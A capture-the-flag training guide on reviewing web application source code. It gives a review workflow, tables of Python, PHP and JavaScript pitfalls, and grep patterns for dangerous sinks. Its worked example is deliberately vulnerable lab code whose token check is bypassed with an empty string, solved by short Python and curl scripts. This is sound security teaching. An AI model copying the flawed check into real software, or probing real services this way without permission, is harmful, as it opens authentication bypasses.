# Source Code Review (White-Box Web)

> **Category:** Web · Advanced · **Difficulty:** Intermediate → Advanced · **Lab demo:** `solves/s40_review.py` (verified ✔)
> **Related:** every vulnerability type · [03 Client-side source](../../challenge-types/source-code-inspection/README.md) · [41 Deployment misconfig](../../challenge-types/container-and-deployment-misconfiguration/README.md)
> **Practice first:** exercise W40 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The challenge gives you (or leaks) the **server's source code**. Your job is to read it like a reviewer: find where untrusted input enters, follow it to dangerous operations, and question every condition.
- **Objective:** Find the bug that the code makes provable, then build the exact input that triggers it.
- **Concepts:** Sources/sinks/sanitisers, data-flow tracing, language-specific gotchas (Python truthiness, `startswith('')`, PHP `==`, JS coercion), dependency versions.
- **Why organisers use it:** Most mid-to-hard web CTF challenges now ship source (often with a `Dockerfile`). Reading it quickly is the core skill.
- **Difficulty:** Intermediate to Advanced.

## Recognition
- **The challenge provides** `app.zip`, `src/`, a GitHub link, a `Dockerfile`/`docker-compose.yml`, or the app exposes `/source`, `.git` ([41](../../challenge-types/container-and-deployment-misconfiguration/README.md)), `.bak` files ([02](../../challenge-types/directory-and-file-discovery/README.md)), or source maps ([04](../../challenge-types/javascript-analysis/README.md)).
- **If source is available, read it before fuzzing.** It turns guessing into proof.

## Prerequisites
- **Essential: the review loop.**
  1. **Where is the flag?** grep for `flag`, `FLAG`, `/flag`, `getenv`, `secret`. Work backwards from it.
  2. **What must be true to reach it?** List the conditions on the path to the flag.
  3. **Which inputs influence those conditions?** Request params, headers, cookies, JSON, files, database contents you can write.
  4. **Question each condition:** can it be true for an input the developer didn't imagine?
- **Language gotchas that make conditions true unexpectedly:**

| Language | Gotcha |
|---|---|
| Python | `s.startswith("")` is True · `"" in s` is True · `None == None` · `if x:` with `[0]`/`"0"`/`{}` · `int("  7 ")` works · `os.path.join(base, "/abs")` discards base |
| PHP | `==` juggling (`"0e1" == "0e2"`, `0 == "a"` in PHP<8) · `strcmp([], "x")` → NULL · `in_array("1abc", [1])` (loose) · `preg_match` stops at the first line without `m`/`s` flags |
| JavaScript | `[] == false` · `"1" == 1` · `parseInt("1e3")` = 1 · `obj[userKey]` → prototype pollution · `RegExp` without anchors |
| SQL/ORM | raw queries with f-strings · `filter(**request.args)` (Django field lookups like `password__startswith`) |

- **Helpful:** Check `Dockerfile`, `requirements.txt` and `package.json` for **vulnerable versions** (known CVEs), and the flag's location (`ENV FLAG=`, `COPY flag.txt /`).
- **Advanced:** Differential reading (two parsers disagree), race windows in code, crypto misuse ([42](../../challenge-types/web-cryptography-mistakes/README.md)), template auto-escape off.

## Tools
| Tool | Use | Command |
|---|---|---|
| grep / ripgrep | Find sinks and the flag | `rg -n "flag|exec\(|eval\(|system\(|render_template_string|pickle|yaml.load|subprocess|innerHTML|\$where" src/` |
| semgrep | Pattern-based bug finding | `semgrep --config p/python src/` (also `p/javascript`, `p/php`) |
| docker compose | Run the challenge locally to test safely | `docker compose up --build` |
| A debugger / print statements | Confirm your reading in the local copy | add `print()` in your local copy only |

### Scripts and automation
- **First-pass grep** (save as `review.sh`):
  ```bash
  rg -n --hidden -S "flag|FLAG|secret|SECRET|getenv|environ" "$1"
  rg -n -S "exec\(|eval\(|system\(|popen|subprocess|shell=True|render_template_string|Markup\(|\|safe|pickle\.loads|yaml\.load|unserialize|innerHTML|dangerouslySetInnerHTML|\$where|child_process|readFile|send_file|open\(" "$1"
  rg -n -S "startswith|endswith|==\s*None|in_array|strcmp|==\s*\$|parseInt|JSON\.parse|merge\(|Object\.assign" "$1"
  ```
- **semgrep:** `semgrep --config auto src/` for a quick broad pass (then verify each finding manually).

## Solving workflow
1. **Inventory:** routes (`@app.route`, `app.get(`, `Route::`), middleware, models, config, Dockerfile, dependencies.
2. **Locate the flag** and every code path that returns it.
3. **For each path, write its conditions** in plain words (e.g. "token must satisfy `SECRET.startswith(token)`").
4. **Attack each condition** with the gotcha table: empty values, types, case, Unicode, very long input, duplicate parameters, missing parameters.
5. **Trace user input to sinks** (SQL, templates, shell, file paths, deserialisers, redirects) and check the sanitisers on the way.
6. **Reproduce locally** (Docker), confirm the input works, then send it to the remote.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"We support short tokens for convenience. Source attached."* Target: `http://localhost:5000/review/flag?token=` (source at `/review/source`).

**Code given to the player:**
<!-- BEGIN lab-source routes/advanced.py:review_flag -->
_Vulnerable code: `challenges/web/scripts/lab/routes/advanced.py`_

```python
@bp.get("/review/flag")
def review_flag():
    token = request.args.get("token", "")
    if REVIEW_SECRET.startswith(token):
        return FLAGS["40"]
    return "denied", 403
```
<!-- END lab-source routes/advanced.py:review_flag -->

**Solve script:**
<!-- BEGIN demo-code s40 -->
_File: `challenges/web/scripts/lab/solves/s40_review.py`_

```python
"""40 Source code review: read the check, ask 'what input makes this condition true?'"""
import requests
from common import BASE, step, show, find_flag, done

src = requests.get(f"{BASE}/review/source").text
show("source", src, 600)
step("REVIEW_SECRET.startswith(token): every string starts with the empty string")
step("Test the edge case directly")
r = requests.get(f"{BASE}/review/flag", params={"token": ""})
show("token=''", r.text)
done(find_flag(r.text))
```
<!-- END demo-code s40 -->

**Actual output:**
<!-- BEGIN demo-output s40 -->
```text
$ python3 solves/s40_review.py
source: @app.get("/review/flag")
def flag():
    token = request.args.get("token", "")
    # Compare only as many characters as the user sent (to "support short tokens")
    if REVIEW_SECRET.startswith(token):
        return FLAG
    return "denied", 403
[*] REVIEW_SECRET.startswith(token): every string starts with the empty string
[*] Test the edge case directly
    token='': FLAG{empty_prefix_matches_everything}
[+] FLAG: FLAG{empty_prefix_matches_everything}
```
<!-- END demo-output s40 -->

**Interpretation:** Working backwards from the flag: the only condition is `REVIEW_SECRET.startswith(token)`. The secret is 32 random hex characters, so guessing is out, and prefix brute force would need the oracle to leak something. But **every string starts with the empty string**: `token=""` makes the condition true. One request.

**Why it works:** "Compare only as many characters as the user sent" lets the *user* choose how much of the secret to check, including none. Correct code compares the full value in constant time: `hmac.compare_digest(token, SECRET)`.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s40 -->
_File: `challenges/web/scripts/lab/solves/s40_review.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 40 Source review from a Kali terminal: read the check, find the input that makes it true (empty token).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s $T/review/source | grep -n -iE 'token|startswith|flag' | head -6
curl -s "$T/review/flag?token=" | tee /tmp/wk/w40; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w40 | head -1)"
```
<!-- END demo-kali s40 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s40 -->
```text
$ bash solves/s40_review.sh
2:@app.get("/review/flag")
3:def flag():
4:    token = request.args.get("token", "")
5:    # Compare only as many characters as the user sent (to "support short tokens")
6:    if REVIEW_SECRET.startswith(token):
7:        return FLAG
FLAG{empty_prefix_matches_everything}
[+] FLAG: FLAG{empty_prefix_matches_everything}
```
<!-- END demo-kali-output s40 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Fuzzing when source is available:** read first; it's faster.
- **Reading everything linearly:** start from the flag and work backwards.
- **Ignoring config/Dockerfile:** the flag path, debug flags, versions and secrets are there.
- **Not testing locally:** remote-only trial and error wastes time and may get you rate-limited.
- **Dead end:** you've analysed every path to the flag with no satisfiable condition. Re-check dependencies for CVEs and look for an indirect path (an SSRF or LFI that reaches internal functionality).

### Advanced techniques and variations
- **Diff against upstream:** if the app is a modified open-source project, `diff` it against the original release; the challenge bug is in the diff.
- **Parser differentials:** two libraries parsing the same URL, JSON or path differently (validation vs use).
- **Dependency CVEs:** check versions with `pip-audit` / `npm audit` / `composer audit`.
- **Dynamic confirmation:** add logging in your local copy to print the values reaching each condition.

## Quick reference
| | |
|---|---|
| **Recognise** | source zip/Dockerfile provided, or leaked via .git/.bak/maps |
| **First 3 actions** | grep flag → list conditions on its path · grep sinks · run locally with Docker |
| **Tools** | ripgrep, semgrep, docker compose |
| **Key gotchas** | `startswith("")` · `None==None` · PHP `==` · JS coercion · unanchored regex |
| **Next steps** | craft input → test locally → remote |
| **Pitfalls** | fuzzing first, linear reading, skipping config |
